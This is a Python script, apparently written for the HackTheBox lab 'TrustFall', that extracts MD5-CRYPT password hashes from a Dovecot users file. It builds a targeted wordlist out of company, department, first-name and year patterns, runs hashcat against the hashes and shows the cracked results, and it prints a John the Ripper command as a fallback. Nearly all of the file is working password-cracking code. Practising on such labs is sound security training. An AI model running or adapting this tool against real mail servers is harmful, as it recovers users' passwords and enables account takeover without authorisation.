#!/usr/bin/env python3
"""
TrustFall - crack dovecot MD5-CRYPT hashes from dovecot-users file.
AraizCorp - Pentest Division
"""

import argparse
import itertools
import re
import subprocess
import sys
from pathlib import Path

BANNER = r"""
    ___                 _         ____
   /   |  ___________  (_)___   / ____/___  ________
  / /| | / ___/ ___/ / / / __ \/ /   / __ \/ ___/ _ \
 / ___ |/ /  / /__/ /_/ / /_/ / /___/ /_/ / /  /  __/
/_/  |_/_/   \___/\__/_/\____/\____/\____/_/   \___/

        AraizCorp - Pentest Division
        Target: TrustFall (HTB)
        Module: Dovecot MD5-CRYPT Cracker
"""

COMPANY = "TrustFall"
DEPARTMENTS = [
    "IT", "SALES", "HR", "MARKETING", "FINANCE", "SUPPORT",
    "ENGINEERING", "ADMIN", "OPS", "SECURITY", "DEV", "ACCOUNTING",
]
FIRSTNAMES = [
    "Santiago", "Alejandro", "Salvador",
    "Martin", "David", "Jake", "Mostafa", "Gabriel",
    "Carlos", "Miguel", "Jose", "Luis", "Ana", "Maria",
    "Juan", "Pedro", "Diego", "Andres", "Fernando", "Ricardo",
]
YEARS = [str(y) for y in range(1970, 2006)]

HASHFILE = Path("hashes.txt")
POTFILE  = Path("cracked.pot")

DOVECOT_RE = re.compile(r"^([^:]+):\{MD5-CRYPT\}(\$1\$[^:]+)")


def parse_dovecot_file(path: Path) -> dict:
    hashes = {}
    with path.open("r", encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            m = DOVECOT_RE.match(line)
            if m:
                hashes[m.group(1)] = m.group(2)
    return hashes


def build_wordlist(wordlist_path: Path) -> int:
    count = 0
    with wordlist_path.open("w", encoding="utf-8") as f:
        for dept, name, year in itertools.product(DEPARTMENTS, FIRSTNAMES, YEARS):
            f.write(f"{COMPANY}{dept}{name}{year}!\n")
            count += 1
    return count


def write_hashfile(hashes: dict) -> None:
    with HASHFILE.open("w", encoding="utf-8") as f:
        for h in hashes.values():
            f.write(h + "\n")


def run_hashcat(wordlist_path: Path) -> None:
    cmd = [
        "hashcat", "-m", "500", "-a", "0",
        str(HASHFILE), str(wordlist_path),
        "--potfile-path", str(POTFILE), "--quiet",
    ]
    print("[*] Ejecutando:", " ".join(cmd))
    subprocess.run(cmd, check=False)


def show_results() -> None:
    if not POTFILE.exists():
        print("[!] No se encontró potfile, nada crackeado.")
        return
    print("\n[+] Resultados:")
    subprocess.run(
        ["hashcat", "-m", "500", str(HASHFILE),
         "--potfile-path", str(POTFILE), "--show"],
        check=False,
    )


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Crack dovecot MD5-CRYPT hashes from a dovecot-users file."
    )
    parser.add_argument("dovecot_file", type=Path,
                        help="Ruta al archivo dovecot-users (ej: ./dovecot-users)")
    parser.add_argument("-o", "--output-wordlist", type=Path,
                        default=Path("wordlist.txt"),
                        help="Ruta de la wordlist generada (default: wordlist.txt)")
    args = parser.parse_args()

    print(BANNER)

    if not args.dovecot_file.exists():
        print(f"[!] No existe el archivo: {args.dovecot_file}")
        sys.exit(1)

    hashes = parse_dovecot_file(args.dovecot_file)
    if not hashes:
        print("[!] No se encontraron hashes MD5-CRYPT en el archivo.")
        sys.exit(1)

    print(f"[+] Usuarios encontrados: {len(hashes)}")
    for user in hashes:
        print(f"    - {user}")

    print("[*] Generando wordlist...")
    n = build_wordlist(args.output_wordlist)
    print(f"[+] Wordlist generada: {args.output_wordlist} ({n} candidatos)")

    write_hashfile(hashes)
    print(f"[+] Hashfile escrito: {HASHFILE}")

    run_hashcat(args.output_wordlist)
    show_results()

    print("\n[*] Si hashcat no está instalado, puedes usar john:")
    print("    john --format=md5crypt hashes.txt --wordlist="
          f"{args.output_wordlist}")


if __name__ == "__main__":
    sys.exit(main())
